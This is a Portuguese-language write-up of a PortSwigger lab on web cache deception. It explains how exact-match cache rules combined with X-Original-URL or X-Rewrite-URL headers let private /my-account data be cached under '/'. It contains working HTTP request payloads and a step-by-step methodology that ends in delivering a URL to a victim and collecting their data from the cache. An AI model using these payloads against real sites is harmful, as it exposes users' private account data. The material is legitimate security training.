# Lab 05 — Exploiting Exact-Match Cache Rules for Web Cache Deception

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-exact-match-cache-rules  
**Categoria:** Web Cache Deception

## Objetivo

Explorar regras de cache por match exato usando headers de override de URL (`X-Original-URL` ou `X-Rewrite-URL`) para fazer o cache armazenar dados sensíveis do endpoint `/my-account` sob uma URL cacheável como `/`.

## Vulnerabilidade

O cache usa regras de match exato (ex.: armazena apenas requisições para `/` ou paths específicos). O servidor respeita headers como `X-Original-URL` para rotear a requisição para um endpoint diferente. Combinando os dois, o atacante faz o cache cachear a URL pública `/` mas o servidor responde com os dados privados de `/my-account`.

## Passos para resolver

1. Identifique qual URL tem regra de cache exato (ex.: requisições para `/` são cacheadas)
2. Descubra se o servidor respeita headers de override como `X-Original-URL`
3. Construa a requisição combinando a URL cacheada com o header que redireciona para `/my-account`
4. Confirme que o cache armazena a resposta com dados sensíveis (`X-Cache: hit` na segunda requisição)
5. Entregue o exploit para a vítima e acesse o cache

## Payload / Arquivo malicioso

**Técnica 1 — Fat GET (corpo em GET):**

```http
GET /my-account HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

_method=POST&data=value
```

O cache vê `GET /my-account` e aplica regra. O servidor pode processar o corpo.

**Técnica 2 — Header Override X-Original-URL:**

```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /my-account
```

O cache vê `GET /` → aplica regra de cache para `/`. O servidor usa `X-Original-URL` para rotear para `/my-account`.

**Técnica 3 — Header X-Rewrite-URL:**

```http
GET / HTTP/1.1
Host: target.com
X-Rewrite-URL: /my-account
```

Metodologia completa de ataque WCD para referência:

```
1. Identificar endpoints com dados sensíveis (autenticação necessária)
2. Testar se sufixos de extensão estática afetam o cache: /my-account/x.js
3. Testar delimitadores: /my-account;x.js, /my-account?x.js
4. Testar normalizações: /static/../my-account, /my-account/..%2fstatic/x.js
5. Confirmar via X-Cache: hit
6. Entregar URL para vítima → aguardar visita → coletar do cache
```

## Por que funciona

Headers como `X-Original-URL` e `X-Rewrite-URL` existem para permitir que proxies reversos e balanceadores de carga reescrevam URLs internamente. Quando o servidor de aplicação respeita esses headers sem que o cache os inclua na chave de cache, cria-se uma dissociação: o cache armazena a resposta sob a chave da URL visível (`/`), mas o conteúdo foi gerado para o endpoint privado (`/my-account`). Qualquer requisição subsequente para `/` recebe os dados sensíveis do cache, independentemente de autenticação.
